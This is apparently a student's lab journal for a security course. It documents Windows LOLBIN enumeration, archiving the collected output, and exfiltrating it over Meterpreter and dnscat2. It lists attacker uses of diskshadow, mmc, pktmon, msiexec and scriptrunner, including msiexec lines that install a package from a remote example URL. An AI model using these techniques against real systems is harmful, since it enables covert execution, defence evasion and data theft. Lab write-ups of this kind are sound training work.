**TASK 1: ENUMERATION**

12 LOLBINs and their outputs:

- whoami /all
  - output: 
<img width="719" height="496" alt="image" src="https://github.com/user-attachments/assets/7bce1222-68bb-4e5a-b96f-f7c725611844" />




- tasklist
  - output: 
<img width="531" height="349" alt="image" src="https://github.com/user-attachments/assets/2c22c839-cb31-4062-bd2f-163df74991b7" />




- netstat
  - output: 
<img width="532" height="348" alt="image" src="https://github.com/user-attachments/assets/fb00fdbc-acdc-4014-a820-5d7aa5b46a89" />
 



- sc query
  - output: 
<img width="529" height="348" alt="image" src="https://github.com/user-attachments/assets/6ec71047-33d6-4ba5-9fb4-4224b48a53a2" />




- net user
  - output: 
<img width="529" height="348" alt="image" src="https://github.com/user-attachments/assets/9dac057c-7fb7-4bc5-8678-6d7130c8ef3c" />




- net localgroup
  - output: 
<img width="529" height="350" alt="image" src="https://github.com/user-attachments/assets/d2e0dda8-fe67-4ad8-ba03-beb7108a237e" />




- net localgroup administrators
  - output: 
<img width="530" height="350" alt="image" src="https://github.com/user-attachments/assets/1c315cd3-c32b-473c-a3e9-24f95228bb64" />




- netsh/ipconfig
  - output: 
<img width="531" height="348" alt="image" src="https://github.com/user-attachments/assets/887f61cd-1ca1-4cfe-ac9e-f77750d5696d" /> 
<img width="528" height="349" alt="image" src="https://github.com/user-attachments/assets/73e14fb6-b482-43b9-abda-a1bb40d3c08f" />
- (No output for netsh because it opens a configuration terminal.)




- netsh advfirewall show allprofiles
  - output: 
<img width="529" height="348" alt="image" src="https://github.com/user-attachments/assets/27ad7d79-e43b-4ad8-8595-2bd4975f47f8" />




- arp -a
  - output: 
<img width="528" height="348" alt="image" src="https://github.com/user-attachments/assets/78b87695-f2ea-4e7d-9ce3-7f7eee6253e8" />




- net session
  - output: 
<img width="531" height="347" alt="image" src="https://github.com/user-attachments/assets/2bcf23ce-f819-4c06-89d7-5a9963a779dd" />




- systeminfo
  - output: 
<img width="530" height="348" alt="image" src="https://github.com/user-attachments/assets/f5470685-56ad-436c-b2c9-cbacaf08e7af" />


**COMMAND USED FOR REDIRECTING:**
- LOLBIN > C:\Users\champuser\temp\*.txt

**COMPRESSION TECHNIQUE COMMANDS:**
- 7zip:
  - <img width="912" height="210" alt="image" src="https://github.com/user-attachments/assets/7a7cc469-0e26-45be-8b70-0c3974a61942" />

- tar:
  - <img width="851" height="19" alt="image" src="https://github.com/user-attachments/assets/0a5d3a18-e2c9-423a-aeb6-91e3b814b8a2" />

- Compress-Archive:
  - <img width="951" height="16" alt="image" src="https://github.com/user-attachments/assets/66e4e924-5d4e-4946-b02a-ffdfd6965d09" />

- makecab:
  - <img width="576" height="155" alt="image" src="https://github.com/user-attachments/assets/e7154d0b-2d6a-4697-83d2-0cfff75d58c1" />
  - <img width="754" height="515" alt="image" src="https://github.com/user-attachments/assets/fd05fbea-c856-4cd0-a6fa-cde2f34c65d7" />



**ADDITIONAL RESEARCH - 5 LOLBINS:**
- Diskshadow.exe
- Uses/flags:
  - diskshadow.exe /s file.txt
  - diskshadow> exec file.exe
- Diskshadow is a tool that exposes the core functionality of the Volume Shadow Copy Service (VSS).
  - Attackers may use it to execute commands from a prepared diskshadow script in order to exfiltrate data from VSS, or execute commands using diskshadow in order to spawn child processes, being able to bypass defensive counter measures.

- Mmc.exe
- Uses/flags:
  - mmc.exe -Embedding C:\Windows\Temp\file.msc
  - mmc.exe gpedit.msc
- Mmc is mainly used to load snap-ins in order to locally/remotely manage the system.
  - Attackers may want to use it in order to launch backgrounded processes and invoke a COM payload, load a payload DLL by configuring COR Profiler registry settings and then launch MMC to bypass UAC, or download and save an .exe to the disk.

- Pktmon.exe
- Uses/flags:
  - pktmon.exe start --etw
  - pktmon.exe filter add -p 445
- Pktmon is mainly used to capture network packets on the Windows 10 with October 2018 update or later.
  - Attackers may use it for reconnaissance, using it to start a packet capture and store log file as PktMon.etl, or change and select certain ports for packet capture.

- Msiexec.exe
- Uses/flags:
  - msiexec /quiet /i file.msi
  - msiexec /q /i https://www.example.org/file.ext
  - msiexec /y C:\Windows\Temp\file.dll
  - msiexec /z C:\Windows\Temp\file.dll
  - msiexec /i C:\Windows\Temp\file.msi TRANSFORMS="https://www.example.org/file.mst" /qb
- Msiexec is mainly used for executing msi files within the Windows System.
  - Attackers may use msiexec in order to install a target .msi file silently, install the target remote and renaming the .msi file silently, to call DllRegisterServer to register a target DLL, to call DllUnregisterServer to un-register a target DLL, and to install a target .msi file from a remote URL and transform it, skipping user input.

- Scriptrunner.exe
- Uses/flags:
  - Scriptrunner.exe -appvscript file.exe
  - Scriptrunner.exe -appvscript \\servername\C$\Windows\Temp\file.cmd
- Scriptrunner is used as a native script launcher for Microsoft Application Virtualization (App-V)
  - Attackers may use it to execute binary through proxy binary to evade defensive counter measures, or the same thing but from an external server.

**Task 2: Exfiltration via C2 Channel**

**Tech Journal Requirements:**

(1) screenshot of the Meterpreter session established
- <img width="650" height="255" alt="image" src="https://github.com/user-attachments/assets/0e9ab138-4a5f-4eaf-809b-cd54e74e4259" />

(2) screenshot showing successful download of each archive,
- <img width="646" height="463" alt="image" src="https://github.com/user-attachments/assets/396f4ae3-02f8-47a0-b7c8-f2fda3289d9a" />

(3) output of ls -la on the Kali side showing all transferred files with correct sizes.
- <img width="615" height="82" alt="image" src="https://github.com/user-attachments/assets/ccaa18ab-748b-48a3-b673-7948c039806c" />

**Task 3: Archive Decompression and Verification**

**Tech Journal Requirements:**

(1) video showing each decompression,
- [Decompression Video](https://github.com/Cdugz/SEC-335-Tech-Journal/blob/main/week4decompression.mp4)

(2) verification that at least one file from each archive is readable and matches the original.
- Original arp.txt:
<img width="521" height="707" alt="image" src="https://github.com/user-attachments/assets/f9eb0e37-31ae-459e-a5e2-6c80127eaa19" />
- Kali arp.txt:
<img width="515" height="751" alt="image" src="https://github.com/user-attachments/assets/a550287f-be1a-4037-ad15-94a91de254cc" />

**Task 4: Non-Standard Protocol Exfiltration**

I researched using dnscat2 and ICMP exfiltration, but was unable to get either to work.
- Managed to get a successful dnscat2 session after much trial and error but ICMP I was unable to figure out.
- dnscat2 session running:
- <img width="610" height="166" alt="image" src="https://github.com/user-attachments/assets/b7ef2b41-835e-4686-af98-560328cf9250" />
- As well as this, I managed to get an output for an attempt at encoding my files.zip in base64, but was unable to find the base64.64 file, nor a proper solution within a reasonable amount of time.
- <img width="1025" height="698" alt="image" src="https://github.com/user-attachments/assets/92067731-5411-4ba8-be57-43a0f831262a" />




